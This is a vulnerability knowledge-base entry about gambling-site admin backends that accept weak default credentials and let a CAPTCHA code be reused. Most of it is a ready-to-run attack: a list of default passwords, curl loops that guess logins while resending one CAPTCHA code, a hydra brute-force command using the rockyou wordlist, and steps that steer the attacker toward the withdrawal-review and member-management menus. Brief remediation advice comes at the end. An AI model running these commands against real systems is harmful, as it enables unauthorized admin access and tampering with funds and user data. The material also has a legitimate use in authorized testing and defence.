---
title: Admin Backend Weak Credentials + CAPTCHA Reuse (Most Common Entry Point for Gambling Sites)
cve: None (business logic)
severity: critical
cvss: 9.1
product: In-house operations/agent backend (white-label system)
versions: Any
ports: 80, 443, 8080, 8443
keywords: weak credentials, admin backend, CAPTCHA reuse, operator, white-label, login
entry: Login endpoints at /admin /manage /agent
verified: false
sources: Compiled from public sources (business logic class, no CVE)
---

## Fingerprinting

```
/admin  /manage  /operator  /agent  /backend
POST /api/admin/login  {"username":"admin","password":"...","captcha":"..."}
```

Common defaults in white-label system backends: `admin/admin`, `admin/123456`, `admin888`, `operator/operator`, `test/test123`; CAPTCHAs often **do not expire after validation**.

## Prerequisites

- Admin backend entry exposed (not limited to intranet);
- A reusable CAPTCHA endpoint (`/api/captcha`).

## PoC

```bash
# 1) Fetch a CAPTCHA once (note the cookie-to-code mapping)
curl -s -c /tmp/c.txt 'https://target/api/captcha' -o /tmp/cap.json && cat /tmp/cap.json

# 2) Try passwords repeatedly with the same code: if it keeps working without changing the code = reuse vulnerability
for p in admin admin123 123456 admin888 operator888; do
  curl -s -b /tmp/c.txt -X POST 'https://target/api/admin/login' \
    -H 'Content-Type: application/json' \
    -d "{\"username\":\"admin\",\"password\":\"$p\",\"captcha\":\"<same code>\"}" \
    -o /dev/null -w "$p %{http_code}\n"
done
# Verdict: multiple requests returning 200/{"code":0} series (not a CAPTCHA error) = reuse confirmed
```

```bash
# 3) Brute force (rate-limited, under 20 attempts/minute)
hydra -l admin -P /usr/share/wordlists/rockyou.txt target https-post-form \
  "/api/admin/login:username=^USER^&password=^PASS^&captcha=8888:F=CAPTCHA error"
```

## Exploitation Steps

1. First confirm whether the CAPTCHA expires (step 2);
2. If reuse works, try a small dictionary (10–20 common passwords is enough);
3. After entering the backend, check the "Withdrawal Review" and "Member Management" menus first to confirm the permission hierarchy;
4. Evidence: one successful login request + response (sanitized cookie).

## Remediation and Mitigation

- One-time CAPTCHA + 5-minute expiration; login failure counting per account+IP; restrict backend to IP whitelist.
- Enforce admin password strength + 2FA.

## References

- OWASP WSTG-ATHN-01; common white-label backend password samples.
